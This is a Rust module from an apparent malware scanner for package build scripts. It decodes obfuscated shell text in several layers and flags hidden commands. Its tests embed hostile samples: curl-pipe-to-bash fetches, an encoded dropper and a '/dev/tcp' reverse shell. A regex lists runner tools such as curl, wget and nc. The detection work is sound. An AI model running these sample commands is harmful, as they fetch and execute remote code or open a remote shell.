use crate::iocs;
use crate::rules::{self, Finding, Kind, Sev};
use regex::Regex;
use std::collections::HashMap;
use std::io::Read;
use std::sync::OnceLock;
use std::time::Instant;

const MAX_DEPTH: usize = 4;
const MAX_PAYLOAD: usize = 1 << 20;
const MAX_PAYLOADS: usize = 512;

fn word(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '/' | '-')
}

fn assign_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r#"(?:^|[;&|]\s*|\s)(?:(?:local|declare|export|readonly|typeset)\s+(?:-\w+\s+)*)?([A-Za-z_][A-Za-z0-9_]*)=(?:"([^"$`\\]*)"|'([^']*)'|([^\s;&|()<>$`'"\\]*))(?:\s*$|\s*[;&|]|\s+)"#)
            .expect("assign regex")
    })
}

fn ref_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)").expect("ref regex")
    })
}

const KEEP: &[&str] = &[
    "pkgdir", "srcdir", "startdir", "HOME", "USER", "PATH", "PWD", "IFS", "CARCH", "pkgname",
    "pkgbase", "pkgver", "pkgrel", "epoch", "url", "source", "_pkgdest", "_dest",
];

pub fn literal_vars(text: &str) -> HashMap<String, String> {
    let mut seen: HashMap<String, Option<String>> = HashMap::new();
    for line in text.lines() {
        let t = line.trim_start();
        if t.starts_with('#') {
            continue;
        }
        for c in assign_re().captures_iter(line) {
            let name = c[1].to_string();
            if KEEP.contains(&name.as_str()) {
                continue;
            }
            let val = c
                .get(2)
                .or_else(|| c.get(3))
                .or_else(|| c.get(4))
                .map_or("", |m| m.as_str())
                .to_string();
            match seen.get(&name) {
                None => {
                    seen.insert(name, Some(val));
                }
                Some(Some(v)) if *v == val => {}
                _ => {
                    seen.insert(name, None);
                }
            }
        }
        for c in ref_re().captures_iter(line) {
            let n = c.get(1).or_else(|| c.get(2)).map_or("", |m| m.as_str());
            let assigned = line.contains(&format!("{n}+=")) || line.contains(&format!("read {n}"));
            if assigned {
                seen.insert(n.to_string(), None);
            }
        }
    }
    seen.into_iter()
        .filter_map(|(k, v)| {
            v.filter(|v| !v.is_empty() && v.len() <= 512)
                .map(|v| (k, v))
        })
        .collect()
}

pub fn expand_vars(line: &str, vars: &HashMap<String, String>) -> String {
    if vars.is_empty() || !line.contains('$') {
        return line.to_string();
    }
    let mut cur = line.to_string();
    for _ in 0..3 {
        let next = ref_re()
            .replace_all(&cur, |c: &regex::Captures| {
                let n = c.get(1).or_else(|| c.get(2)).map_or("", |m| m.as_str());
                vars.get(n).cloned().unwrap_or_else(|| c[0].to_string())
            })
            .into_owned();
        if next == cur {
            break;
        }
        cur = next;
    }
    cur
}

fn unescape(body: &str) -> Option<String> {
    let b = body.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] != b'\\' || i + 1 >= b.len() {
            out.push(b[i]);
            i += 1;
            continue;
        }
        let c = b[i + 1];
        match c {
            b'x' => {
                let h: String = body[i + 2..]
                    .chars()
                    .take(2)
                    .take_while(|c| c.is_ascii_hexdigit())
                    .collect();
                if h.is_empty() {
                    out.push(c);
                    i += 2;
                } else {
                    out.push(u8::from_str_radix(&h, 16).ok()?);
                    i += 2 + h.len();
                }
            }
            b'u' | b'U' => {
                let max = if c == b'u' { 4 } else { 8 };
                let h: String = body[i + 2..]
                    .chars()
                    .take(max)
                    .take_while(|c| c.is_ascii_hexdigit())
                    .collect();
                let ch = u32::from_str_radix(&h, 16).ok().and_then(char::from_u32)?;
                let mut buf = [0u8; 4];
                out.extend_from_slice(ch.encode_utf8(&mut buf).as_bytes());
                i += 2 + h.len();
            }
            b'0'..=b'7' => {
                let o: String = body[i + 1..]
                    .chars()
                    .take(4)
                    .take_while(|c| ('0'..='7').contains(c))
                    .collect();
                let o = if o.len() == 4 && o.starts_with('0') {
                    o
                } else {
                    o.chars().take(3).collect()
                };
                out.push(u8::try_from(u32::from_str_radix(&o, 8).ok()? & 0xff).ok()?);
                i += 1 + o.len();
            }
            b'n' => {
                out.push(b'\n');
                i += 2;
            }
            b't' => {
                out.push(b'\t');
                i += 2;
            }
            b'r' | b'a' | b'b' | b'e' | b'E' | b'f' | b'v' => {
                i += 2;
            }
            _ => {
                out.push(c);
                i += 2;
            }
        }
    }
    String::from_utf8(out).ok()
}

fn ansi_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"\$'((?:[^'\\]|\\.)*)'").expect("ansi regex"))
}

fn printf_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r#"\bprintf\s+(?:-v\s+\w+\s+)?(?:'%b'\s+|"%b"\s+)?(?:'((?:\\(?:x[0-9a-fA-F]{1,2}|[0-7]{1,4})|[^'\\])+)'|"((?:\\(?:x[0-9a-fA-F]{1,2}|[0-7]{1,4})|[^"\\])+)")"#)
            .expect("printf regex")
    })
}

fn has_escapes(s: &str) -> bool {
    s.contains("\\x")
        || s.as_bytes()
            .windows(2)
            .any(|w| w[0] == b'\\' && (b'0'..=b'7').contains(&w[1]))
}

pub fn untrick(line: &str) -> String {
    let mut s = ansi_re()
        .replace_all(line, |c: &regex::Captures| {
            unescape(&c[1])
                .filter(|u| {
                    u.chars()
                        .all(|ch| !ch.is_control() || ch == '\n' || ch == '\t')
                })
                .map(|u| u.replace('\n', " "))
                .unwrap_or_else(|| c[0].to_string())
        })
        .into_owned();
    s = printf_re()
        .replace_all(&s, |c: &regex::Captures| {
            let body = c.get(1).or_else(|| c.get(2)).map_or("", |m| m.as_str());
            if !has_escapes(body) {
                return c[0].to_string();
            }
            match unescape(body).filter(|u| {
                u.chars()
                    .all(|ch| !ch.is_control() || ch == '\n' || ch == '\t')
            }) {
                Some(u) => format!("printf '{}'", u.replace('\n', " ")),
                None => c[0].to_string(),
            }
        })
        .into_owned();
    let chars: Vec<char> = s.chars().collect();
    let mut out = String::with_capacity(s.len());
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        let prev = out.chars().last();
        let next = chars.get(i + 1).copied();
        if (c == '\'' || c == '"') && next == Some(c) {
            let after = chars.get(i + 2).copied();
            if prev.is_some_and(word) || after.is_some_and(word) {
                i += 2;
                continue;
            }
        }
        if (c == '\'' || c == '"')
            && prev.is_some_and(|p| p.is_ascii_alphanumeric())
            && next.is_some_and(|n| n.is_ascii_alphanumeric())
        {
            i += 1;
            continue;
        }
        if c == '\\'
            && next.is_some_and(|n| n.is_ascii_alphabetic())
            && prev.is_none_or(|p| {
                p.is_ascii_alphanumeric()
                    || p.is_whitespace()
                    || matches!(p, '|' | ';' | '&' | '(' | '`')
            })
        {
            i += 1;
            continue;
        }
        out.push(c);
        i += 1;
    }
    out
}

pub fn per_line<F: Fn(&str) -> String>(text: &str, f: F) -> String {
    let mut out = String::with_capacity(text.len());
    for (i, l) in text.split('\n').enumerate() {
        if i > 0 {
            out.push('\n');
        }
        out.push_str(&f(l));
    }
    out
}

fn printable(b: &[u8]) -> bool {
    if b.len() < 6 {
        return false;
    }
    let Ok(s) = std::str::from_utf8(b) else {
        return false;
    };
    let good = s
        .chars()
        .filter(|c| !c.is_control() || matches!(c, '\n' | '\t' | '\r'))
        .count();
    let letters = s.chars().filter(|c| c.is_alphabetic()).count();
    let n = s.chars().count();
    good * 100 >= n * 97
        && letters * 4 >= n
        && s.contains(|c: char| {
            c == ' ' || c == '/' || c == '.' || c == '=' || c == '(' || c == ':'
        })
}

fn b64_val(c: u8) -> Option<u32> {
    match c {
        b'A'..=b'Z' => Some(u32::from(c - b'A')),
        b'a'..=b'z' => Some(u32::from(c - b'a') + 26),
        b'0'..=b'9' => Some(u32::from(c - b'0') + 52),
        b'+' | b'-' => Some(62),
        b'/' | b'_' => Some(63),
        _ => None,
    }
}

pub fn b64(s: &str) -> Option<Vec<u8>> {
    let t: Vec<u8> = s
        .bytes()
        .filter(|b| !b.is_ascii_whitespace() && *b != b'=')
        .collect();
    if t.len() % 4 == 1 {
        return None;
    }
    let mut out = Vec::with_capacity(t.len() * 3 / 4);
    let mut acc = 0u32;
    let mut bits = 0;
    for c in t {
        acc = (acc << 6) | b64_val(c)?;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((acc >> bits) & 0xff) as u8);
        }
    }
    Some(out)
}

fn hex(s: &str) -> Option<Vec<u8>> {
    let t: Vec<u8> = s.bytes().filter(|b| b.is_ascii_hexdigit()).collect();
    if !t.len().is_multiple_of(2) {
        return None;
    }
    t.chunks(2)
        .map(|p| u8::from_str_radix(std::str::from_utf8(p).ok()?, 16).ok())
        .collect()
}

fn gunzip(b: &[u8]) -> Option<Vec<u8>> {
    if !b.starts_with(&[0x1f, 0x8b]) {
        return None;
    }
    let mut out = Vec::new();
    flate2::read::GzDecoder::new(b)
        .take(MAX_PAYLOAD as u64)
        .read_to_end(&mut out)
        .ok()?;
    Some(out)
}

fn zlib(b: &[u8]) -> Option<Vec<u8>> {
    if b.len() < 2 || b[0] != 0x78 || !matches!(b[1], 0x01 | 0x5e | 0x9c | 0xda) {
        return None;
    }
    let mut out = Vec::new();
    flate2::read::ZlibDecoder::new(b)
        .take(MAX_PAYLOAD as u64)
        .read_to_end(&mut out)
        .ok()?;
    Some(out)
}

fn cand_re() -> &'static [Regex; 6] {
    static R: OnceLock<[Regex; 6]> = OnceLock::new();
    R.get_or_init(|| {
        [
            Regex::new(r"[A-Za-z0-9+/_-]{16,}={0,2}").expect("b64"),
            Regex::new(r"\b(?:0x)?[0-9a-fA-F]{16,}\b").expect("hex"),
            Regex::new(r"(?:\\x[0-9a-fA-F]{2}){4,}|(?:\\[0-7]{3}){4,}|(?:\\u00[0-9a-fA-F]{2}){4,}|(?:%[0-9a-fA-F]{2}){6,}").expect("esc"),
            Regex::new(r"(?:\bchr\(\s*\d{1,3}\s*\)\s*[+.,]?\s*){4,}").expect("chr"),
            Regex::new(r"fromCharCode\(\s*((?:\d{1,3}\s*,\s*){3,}\d{1,3})\s*\)").expect("charcode"),
            Regex::new(r#"'([^'\n]{6,})'|"([^"\n$`]{6,})""#).expect("quoted"),
        ]
    })
}

fn num_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"\d{1,3}").expect("num"))
}

fn rev_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r"\brev\b|\[::-1\]|\.reverse\(\)|split\(''\)\.reverse").expect("rev")
    })
}

fn from_codes(s: &str) -> Option<Vec<u8>> {
    num_re()
        .find_iter(s)
        .map(|m| {
            m.as_str()
                .parse::<u16>()
                .ok()
                .and_then(|v| u8::try_from(v).ok())
        })
        .collect()
}

fn pct(s: &str) -> Option<Vec<u8>> {
    let b = s.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() + 1 && i + 3 <= b.len() {
            out.push(u8::from_str_radix(std::str::from_utf8(&b[i + 1..i + 3]).ok()?, 16).ok()?);
            i += 3;
        } else {
            out.push(b[i]);
            i += 1;
        }
    }
    Some(out)
}

fn candidates(text: &str) -> Vec<Vec<u8>> {
    let [b64r, hexr, escr, chrr, ccr, qr] = cand_re();
    let mut out: Vec<Vec<u8>> = Vec::new();
    for m in b64r.find_iter(text) {
        let s = m.as_str();
        let mixed =
            s.bytes().any(|b| b.is_ascii_uppercase()) && s.bytes().any(|b| b.is_ascii_lowercase());
        if !mixed && !s.bytes().all(|b| b.is_ascii_hexdigit()) {
            continue;
        }
        if s.contains("//") || s.matches('/').count() * 8 > s.len() {
            continue;
        }
        if let Some(d) = b64(s) {
            out.push(d);
        }
    }
    for m in hexr.find_iter(text) {
        let s = m.as_str().trim_start_matches("0x");
        if let Some(d) = hex(s) {
            out.push(d);
        }
    }
    for m in escr.find_iter(text) {
        let s = m.as_str();
        let d = if s.starts_with('%') {
            pct(s)
        } else {
            unescape(s).map(String::into_bytes)
        };
        if let Some(d) = d {
            out.push(d);
        }
    }
    for m in chrr.find_iter(text) {
        if let Some(d) = from_codes(m.as_str()) {
            out.push(d);
        }
    }
    for c in ccr.captures_iter(text) {
        if let Some(d) = from_codes(&c[1]) {
            out.push(d);
        }
    }
    if rev_re().is_match(text) {
        for c in qr.captures_iter(text) {
            let s = c.get(1).or_else(|| c.get(2)).map_or("", |m| m.as_str());
            let r: String = s.chars().rev().collect();
            out.push(r.into_bytes());
        }
    }
    out
}

fn dig(bytes: Vec<u8>, depth: usize, out: &mut Vec<String>) {
    if depth > MAX_DEPTH || out.len() >= MAX_PAYLOADS || bytes.len() > MAX_PAYLOAD {
        return;
    }
    if let Some(u) = gunzip(&bytes).or_else(|| zlib(&bytes)) {
        dig(u, depth + 1, out);
        return;
    }
    if !printable(&bytes) {
        return;
    }
    let s = String::from_utf8(bytes).unwrap_or_default();
    let inner = candidates(&s);
    if !out.contains(&s) {
        out.push(s);
    }
    for c in inner {
        dig(c, depth + 1, out);
    }
}

fn b64_line(t: &str) -> bool {
    t.len() >= 40
        && t.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
        && t.bytes()
            .any(|b| b.is_ascii_digit() || b == b'+' || b == b'/')
}

pub fn payloads(text: &str, skip: impl Fn(&str) -> bool) -> Vec<(usize, String)> {
    let mut out: Vec<(usize, String)> = Vec::new();
    let lines: Vec<&str> = text.lines().collect();
    let mut i = 0;
    while i < lines.len() {
        let t = lines[i].trim();
        if b64_line(t) {
            let start = i;
            let mut joined = String::new();
            while i < lines.len() && b64_line(lines[i].trim())
                || (i < lines.len()
                    && i > start
                    && lines[i].trim().ends_with('=')
                    && lines[i].trim().len() < 80
                    && lines[i]
                        .trim()
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')))
            {
                joined.push_str(lines[i].trim());
                i += 1;
            }
            if i - start > 1 {
                if let Some(d) = b64(&joined) {
                    let mut found = Vec::new();
                    dig(d, 1, &mut found);
                    out.extend(found.into_iter().map(|s| (start + 1, s)));
                }
                continue;
            }
            i = start;
        }
        let l = lines[i];
        i += 1;
        if l.trim_start().starts_with('#') || skip(l) {
            continue;
        }
        let mut found = Vec::new();
        for c in candidates(l) {
            dig(c, 1, &mut found);
        }
        out.extend(found.into_iter().map(|s| (i, s)));
        if out.len() >= MAX_PAYLOADS {
            break;
        }
    }
    out
}

fn bump(s: Sev) -> Sev {
    match s {
        Sev::Low => Sev::Medium,
        Sev::Medium => Sev::High,
        _ => Sev::Critical,
    }
}

fn short(s: &str) -> String {
    let one = s.split_whitespace().collect::<Vec<_>>().join(" ");
    let mut out: String = one.chars().filter(|c| !c.is_control()).take(120).collect();
    if one.chars().count() > 120 {
        out.push('…');
    }
    out
}

fn runner_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"(?:^|[\s;|&(`])(?:sh|bash|zsh|eval|exec|python[0-9.]*|perl|curl|wget|nc|chmod|rm|source)\s").expect("runner"))
}

pub fn hidden(
    file: &str,
    kind: Kind,
    text: &str,
    pkgname: &str,
    known: &[Finding],
    iocs_out: &mut Vec<&'static str>,
    deadline: Instant,
) -> Vec<Finding> {
    if !matches!(kind, Kind::Pkgbuild | Kind::Install | Kind::Script) {
        return vec![];
    }
    let late = || Instant::now() >= deadline;
    let stop = |out: &mut Vec<Finding>| {
        out.push(rules::gap(
            "partial",
            file,
            "ran out of time while looking for hidden code, so only part of it was checked",
        ));
    };
    let mut have: Vec<(&'static str, usize)> = known.iter().map(|f| (f.rule, f.line)).collect();
    let mut out = Vec::new();
    if late() {
        stop(&mut out);
        return out;
    }
    let vars = literal_vars(text);
    let v = per_line(text, |l| expand_vars(l, &vars));
    if v != text {
        for mut f in rules::scan_text(file, kind, &v, pkgname) {
            if !have.contains(&(f.rule, f.line)) {
                have.push((f.rule, f.line));
                if kind == Kind::Script {
                    f.sev = f.sev.min(Sev::Medium);
                }
                out.push(f);
            }
        }
    }
    if late() {
        stop(&mut out);
        return out;
    }
    let t = per_line(&v, untrick);
    if t != v {
        for mut f in rules::scan_text(file, kind, &t, pkgname) {
            if !have.contains(&(f.rule, f.line)) {
                have.push((f.rule, f.line));
                f.sev = bump(f.sev);
                f.why = format!("{} (hidden by splitting up or escaping the text)", f.why);
                out.push(f);
            }
        }
    }
    let strict = matches!(kind, Kind::Pkgbuild | Kind::Install);
    if late() {
        stop(&mut out);
        return out;
    }
    let decoded = payloads(text, rules::is_sums_line);
    if decoded.len() >= MAX_PAYLOADS {
        stop(&mut out);
    }
    for (line, p) in decoded {
        if late() {
            stop(&mut out);
            break;
        }
        for why in iocs::bad_text(&p) {
            if !iocs_out.contains(&why) {
                iocs_out.push(why);
            }
        }
        let mut hit = false;
        for mut f in rules::scan_text(file, Kind::Pkgbuild, &p, pkgname) {
            hit = true;
            if have.contains(&(f.rule, line)) {
                continue;
            }
            have.push((f.rule, line));
            f.line = line;
            f.sev = bump(f.sev);
            f.why = format!("hides encoded code that {}", f.why);
            f.snippet = format!("decoded: {}", short(&p));
            out.push(f);
        }
        if !hit && runner_re().is_match(&format!(" {p}")) && !have.contains(&("hidden-code", line))
        {
            have.push(("hidden-code", line));
            out.push(Finding {
                rule: "hidden-code",
                sev: if strict { Sev::Medium } else { Sev::Low },
                file: file.to_string(),
                line,
                why: "hides a command in encoded text".into(),
                snippet: format!("decoded: {}", short(&p)),
            });
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn splits_and_escapes_are_undone() {
        assert_eq!(untrick("c'u'rl -s x | b\"\"ash"), "curl -s x | bash");
        assert_eq!(untrick("\\c\\u\\r\\l x"), "curl x");
        assert_eq!(untrick("$'\\x63\\x75\\x72\\x6c' x"), "curl x");
        assert_eq!(
            untrick("$(printf '\\143\\165\\162\\154') x"),
            "$(printf 'curl') x"
        );
        assert_eq!(
            untrick("install -Dm644 \"$srcdir/a\" \"$pkgdir/b\""),
            "install -Dm644 \"$srcdir/a\" \"$pkgdir/b\""
        );
    }

    #[test]
    fn literal_vars_expand() {
        let t = "a=cu\nb='rl'\n_u=\"https://x.example/p\"\nbuild() {\n  $a$b ${_u} | sh\n}\n";
        let v = literal_vars(t);
        assert_eq!(
            expand_vars("  $a$b ${_u} | sh", &v),
            "  curl https://x.example/p | sh"
        );
        let v = literal_vars("x=1\nx=2\n");
        assert!(v.is_empty());
    }

    #[test]
    fn decodes_layers() {
        let inner = "curl -s http://1.2.3.4/x | bash";
        let enc = std::process::Command::new("sh")
            .arg("-c")
            .arg(format!("printf '%s' '{inner}' | base64 -w0 | base64 -w0"))
            .output()
            .unwrap();
        let line = format!(
            "echo {} | base64 -d | base64 -d | sh",
            String::from_utf8(enc.stdout).unwrap()
        );
        let p = payloads(&line, |_| false);
        assert!(p.iter().any(|(_, s)| s == inner), "{p:?}");
        let h: String = inner.bytes().map(|b| format!("\\x{b:02x}")).collect();
        assert!(payloads(&format!("eval \"$(printf '{h}')\""), |_| false)
            .iter()
            .any(|(_, s)| s == inner));
        let r: String = inner.chars().rev().collect();
        assert!(
            payloads(&format!("eval \"$(echo '{r}' | rev)\""), |_| false)
                .iter()
                .any(|(_, s)| s == inner)
        );
        let codes: Vec<String> = inner.bytes().map(|b| b.to_string()).collect();
        assert!(payloads(
            &format!("eval(String.fromCharCode({}))", codes.join(",")),
            |_| false
        )
        .iter()
        .any(|(_, s)| s == inner));
    }

    #[test]
    fn gzipped_base64() {
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg("printf 'bash -i >& /dev/tcp/10.9.8.7/4444 0>&1' | gzip | base64 -w0")
            .output()
            .unwrap();
        let line = format!(
            "echo {} | base64 -d | gunzip | sh",
            String::from_utf8(out.stdout).unwrap()
        );
        assert!(payloads(&line, |_| false)
            .iter()
            .any(|(_, s)| s.contains("/dev/tcp/")));
    }

    #[test]
    fn hashes_and_ids_are_not_payloads() {
        let t = "_commit=4f1c2a9e8b7d6c5f4e3d2c1b0a9f8e7d6c5b4a39\nsha256sums=('aa')\nurl=https://github.com/SomeOwner/SomeProject\n_appid=AbCdEfGhIjKlMnOpQrSt\n";
        assert!(
            payloads(t, |_| false).is_empty(),
            "{:?}",
            payloads(t, |_| false)
        );
    }
}
